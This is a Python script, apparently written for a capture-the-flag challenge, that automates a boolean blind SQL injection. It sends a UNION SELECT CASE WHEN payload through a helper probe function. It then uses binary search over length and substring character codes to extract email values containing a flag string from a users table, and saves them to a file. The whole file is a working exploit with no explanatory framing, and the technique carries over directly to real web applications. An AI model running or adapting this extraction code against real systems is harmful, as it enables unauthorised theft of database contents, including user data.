import sys,time,os
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
import sqli_blind as S
def oracle(cond):
    for attempt in range(4):
        st,b=S.raw_probe("' UNION SELECT CASE WHEN (%s) THEN 'mykey42' ELSE 'zzz' END -- " % cond)
        if st in (200,403):
            time.sleep(0.55)
            return st==200
        time.sleep(3)
    raise SystemExit("oracle fail")
def intval(expr, lo=0, hi=300):
    while lo<hi:
        mid=(lo+hi)//2
        if oracle(f"({expr})>{mid}"): lo=mid+1
        else: hi=mid
    return lo
def extract(expr, label, lo=32, hi=126):
    L=intval(f"length(({expr}))",0,200)
    print(f"[{label}] len={L}", flush=True)
    out=[]
    for i in range(1,L+1):
        a,b=lo,hi
        while a<b:
            mid=(a+b)//2
            if oracle(f"unicode(substr(({expr}),{i},1))>{mid}"): a=mid+1
            else: b=mid
        out.append(chr(a))
        print(f"[{label}] {i}/{L}: {''.join(out)}", flush=True)
    return ''.join(out)
E1="SELECT email FROM users WHERE email LIKE '%BYPASS_CTF{%' LIMIT 1"
em1=extract(E1,"email1")
print("EMAIL1 =",repr(em1))
q=em1.replace("'","''")
E2=f"SELECT email FROM users WHERE email LIKE '%BYPASS_CTF{{%' AND email <> '{q}' LIMIT 1"
em2=extract(E2,"email2")
print("EMAIL2 =",repr(em2))
open('/home/thinh/ctf/bypassctf/scratch/72/flag_emails.txt','w').write(em1+"\n"+em2+"\n")
print("DONE")
